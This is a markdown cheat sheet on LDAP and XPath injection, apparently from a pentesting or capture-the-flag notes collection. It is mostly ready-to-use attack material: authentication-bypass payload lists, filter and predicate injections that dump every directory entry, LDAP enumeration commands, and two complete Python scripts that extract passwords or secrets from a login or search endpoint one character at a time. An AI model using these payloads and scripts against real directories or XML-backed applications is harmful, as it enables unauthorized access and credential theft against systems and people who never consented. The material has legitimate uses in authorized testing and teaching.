# LDAP / XPath Injection

Both bugs inject syntax into a query over structured data: LDAP filters over directory entries and XPath expressions over XML documents. The query syntax uses balanced parentheses or quotes, so payloads usually need to close the current expression, add a condition, and balance the rest of the query.

## LDAP Injection

Use when login, search, or profile lookup hits a directory (OpenLDAP, Active Directory, 389 Directory Server). Common parameters: `uid`, `username`, `cn`, `mail`, `password`, `filter`, `search`.

### Filter Syntax

```text
(attr=value)                    equality
(attr=*)                        wildcard: attribute exists
(&(a=b)(c=d))                   AND
(|(a=b)(c=d))                   OR
(!(a=b))                        NOT
```

Characters that matter inside a value:

```text
*       wildcard
( )     filter grouping
& | !   logical operators
\       escape prefix
\28 \29 \2a \5c \00   escaped ( ) * \ NUL
```

### Detection

Send a normal value, then a value with filter metacharacters:

```text
*
*(
)*
*)(&
admin*
```

Signs of injection:

```text
500 errors or stack traces mentioning LDAP, filter, DN, or Protocol error
login succeeds with * or admin*
search returns all entries when it should return one
response time changes for broad wildcard filters
```

Try `*` in each login field. If the backend builds `(&(uid=USER)(password=PASS))`, sending `*` for both values matches the first directory entry that has both attributes.

### Auth Bypass Payloads

Try these in the username and password fields independently and together:

```text
*
*)(&
*)(|(&
admin)(&)
admin)(|(password=*))
*)(uid=*))(|(uid=*
*))(|(uid=*)
*)(|(objectClass=*))
*)(|(uid=admin))
```

Example: if the filter is `(&(uid=USER)(password=PASS))`, a username payload that closes the uid clause and injects an alternative clause can change the effective filter. Whether a payload works depends on how the backend concatenates and validates the input; check for an error or a successful login rather than assuming one fixed string.

Common field-specific tricks:

```text
username: *
password: *
username: admin*
password: anything
username: *)(|(uid=admin))
password: *
```

If the app first looks up a user by username and then compares the password attribute, target the username lookup first:

```text
admin)(|(uid=*))
admin*
```

### Search Filter Injection

Search endpoints often build `(&(objectClass=person)(cn=INPUT))`. Injecting a wildcard or extra clause can list every user, bypass a tenant filter, or reveal attributes:

```text
*
*)(|(cn=*))
*)(|(objectClass=*))
*)(|(mail=*))
*)(&(objectClass=*))
```

Entry points to test:

```text
/login              username, password
/search?q=          cn, uid, mail, displayName
/api/users?filter=  raw LDAP filter parameter
/profile?user=      uid, sAMAccountName, userPrincipalName
```

If the app passes a raw filter parameter, do not stop at wildcards: add projected attributes and search the whole subtree when the endpoint allows it.

### Blind Boolean Exfil

When the response does not show entries, use a condition that changes the result count or login success. The attribute name (`description`, `userPassword`, `mail`, `flag`, `password`) depends on the directory schema; discover attributes with anonymous reads, error messages, or a search endpoint.

If the input is inserted as `(&(uid=INPUT)(password=PASS))`, a payload shaped like `*)(CONDITION` can make the outer filter depend on `CONDITION`. Wildcard matching leaks a prefix one character at a time:

```text
*)(|(description=a*))
*)(|(description=b*))
*)(|(description=fl*))
*)(|(description=fla*))
```

Example oracle loop against a search endpoint that returns a result count/body difference:

```python
import string
import requests

URL = "http://HOST/search"
CHARS = string.ascii_lowercase + string.digits + "{}_-"

def oracle(prefix):
    payload = f"*)(|(description={prefix}*))"
    r = requests.get(URL, params={"q": payload}, timeout=5)
    return "1 result" in r.text  # adjust to the real success marker

known = ""
for _ in range(64):
    for c in CHARS:
        if oracle(known + c):
            known += c
            print(known, flush=True)
            break
    else:
        break
print("result:", known)
```

For login-based blind injection, inject into whichever field reaches the filter without requiring the unknown password, or inject a condition into both fields so the AND/OR grouping is controlled by your payload. Always balance parentheses: if the original filter opened `(&(uid=...`, closing it early then adding an OR clause usually needs a matching closing parenthesis at the end.

Other bases:

```text
(&(uid=admin)(userPassword=fl*))
(|(description=flag*)(description=*))
(!(description=flag*))
```

For numeric/boolean attributes use equality; for case-insensitive `cn`/`mail` attributes, adjust character case. Some directories restrict anonymous search or wildcard matching; use an authenticated account if one is available.

### DN And Attribute Tricks

When input reaches a distinguished name or base DN:

```text
cn=admin,dc=example,dc=com
cn=admin,ou=users,dc=example,dc=com
..\..\..
*
```

Check whether changing `base`/`dn`/`searchBase` lets you escape a tenant subtree or read the root DSE. Anonymous bind tests:

```bash
ldapwhoami -x -H ldap://HOST
ldapsearch -x -H ldap://HOST -b '' -s base namingContexts
ldapsearch -x -H ldap://HOST -b 'dc=example,dc=com' -s sub '(objectClass=*)' '*'
```

Active Directory common attributes:

```text
sAMAccountName, userPrincipalName, mail, displayName, memberOf, description,
userAccountControl, servicePrincipalName, info, comment
```

### LDAP Tooling

```bash
ldapsearch -x -H ldap://HOST -D 'cn=reader,dc=example,dc=com' -w 'PASSWORD' \
  -b 'dc=example,dc=com' '(objectClass=*)' dn cn mail description

nmap -p 389,636,3268,3269 --script ldap-rootdse,ldap-search HOST
```

Gui/Python options: Apache Directory Studio, JXplorer, and `ldap3` for scripted bind/search tests. Use `ldapsearch` to learn the schema and attribute names, then return to the injection point with the right attribute.

## XPath Injection

Use when user input is inserted into an XPath expression over XML: XML-backed login, configuration lookups, product/user search, SAML/XML apps, or Java/.NET XPath calls. Error messages such as `XPathException`, `Invalid XPath expression`, `javax.xml.xpath`, or `lxml` reveal the sink.

### Detection

Try inputs that break the expression or change logic:

```text
'
"
''
)
]
*[1]
```

Compare with a clean input and look for errors, different result counts, or login success. If input is inside a single-quoted string, `'` breaks out; if inside double quotes, use `"`.

### Auth Bypass Payloads

Typical login expression:

```xpath
//users/user[username/text()='USER' and password/text()='PASS']/id/text()
```

If injecting into a single quoted field, try:

```text
' or '1'='1
' or 1=1 or 'a'='a
admin' or '1'='1
admin' or '1'='1' or 'x'='x
') or ('1'='1
' or true() or 'a'='b
```

For the both-field expression above, set both username and password to `' or '1'='1` so the OR clauses make the whole predicate true regardless of operator precedence, or use `' or 1=1 or 'a'='a` in one field when the trailing clause still permits it.

XPath 1.0 has no comment operator like SQL `--`, so syntax must stay balanced. String literals cannot be escaped with a backslash; use `concat()` when you need to embed both quote types.

### Error-Based Queries

If the app displays XPath errors, inject node count/name functions to learn the document structure:

```text
' or count(/*)=1 or 'a'='b
' or name(/*)='users' or 'a'='b
' or local-name(/*[1])='users' or 'a'='b
' or count(//*)>5 or 'a'='b
' or count(//user)=3 or 'a'='b
```

Try to make the expression return a path or string directly when the query result is reflected:

```text
' or string(//user[1]/password) or 'a'='b
' or //user[1]/password
```

### Blind Boolean Exfil

XPath functions let you test the document one character at a time. Use the same balanced predicate shape as the auth bypass:

```text
' or substring(string(//user[1]/password),1,1)='a' or 'a'='b
' or substring(string(/*),1,1)='f' or 'a'='b
' or string-length(string(//user[1]/password))=32 or 'a'='b
' or contains(string(//user[1]/password),'flag') or 'a'='b'
' or starts-with(string(//user[1]/password),'CTF{') or 'a'='b'
' or name(//*[1])='users' or 'a'='b'
```

If the input is used in a simple predicate like `//user[username/text()='INPUT']`, put the condition directly after the break-out:

```text
' or substring(//user[1]/password/text(),1,1)='a' or 'a'='b
```

Python blind loop:

```python
import string
import requests

URL = "http://HOST/login"
CHARS = string.ascii_lowercase + string.digits + "{}_-"

def oracle(condition):
    payload = f"' or {condition} or 'a'='b"
    r = requests.post(URL, data={"username": payload, "password": "x"}, timeout=5)
    return "welcome" in r.text.lower()  # adjust to real success marker

known = ""
for pos in range(1, 80):
    for c in CHARS:
        condition = f"substring(string(//user[1]/password),{pos},1)='{c}'"
        if oracle(condition):
            known += c
            print(known, flush=True)
            break
    else:
        break
print("result:", known)
```

Adjust the node path (`//user[1]/password`, `//*[1]`, `//secret`) to the target document. For attributes use `@attr` (for example `//user[1]/@role`); for text nodes use `text()`. `string()` converts node-sets to a string so `substring()` works reliably across engines.

### Useful XPath 1.0 Functions

```text
string()          node-set to string
substring()       extract characters
string-length()   length of a string
contains()        substring test
starts-with()     prefix test
count()           count nodes
name()            node qualified name
local-name()      node local name
normalize-space() trim/collapse whitespace
concat()          build strings including quotes
true() / false()  boolean constants
not()             boolean negation
```

XPath 2.0/3.0 engines may additionally support `matches()`, `ends-with()`, `upper-case()`, and `doc()`/`document()`; test whether the engine errors on XPath 2.0 syntax before relying on these.

### XPath Checklist

1. Find XML-backed features and test quote/parenthesis breakouts.
2. Determine the document structure with `count()`, `name()`, and error messages.
3. Try auth bypass payloads in both fields or close the predicate and add `or 1=1 or 'a'='a`.
4. Switch to blind boolean extraction with `substring()`/`contains()`/`starts-with()`.
5. Check whether XML parsing also has XXE or entity expansion issues (see [XXE](xxe.md)).

## References

- [PortSwigger: LDAP injection](https://portswigger.net/web-security/ldap-injection)
- [PortSwigger: XPath injection](https://portswigger.net/web-security/xpath-injection)
- [HackTricks: LDAP Injection](https://book.hacktricks.wiki/en/pentesting-web/ldap-injection.html)
- [HackTricks: XPath Injection](https://book.hacktricks.wiki/en/pentesting-web/xpath-injection.html)
- [OWASP: LDAP Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html)
- [PayloadsAllTheThings: LDAP Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection)
- [PayloadsAllTheThings: XPath Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XPath%20Injection)
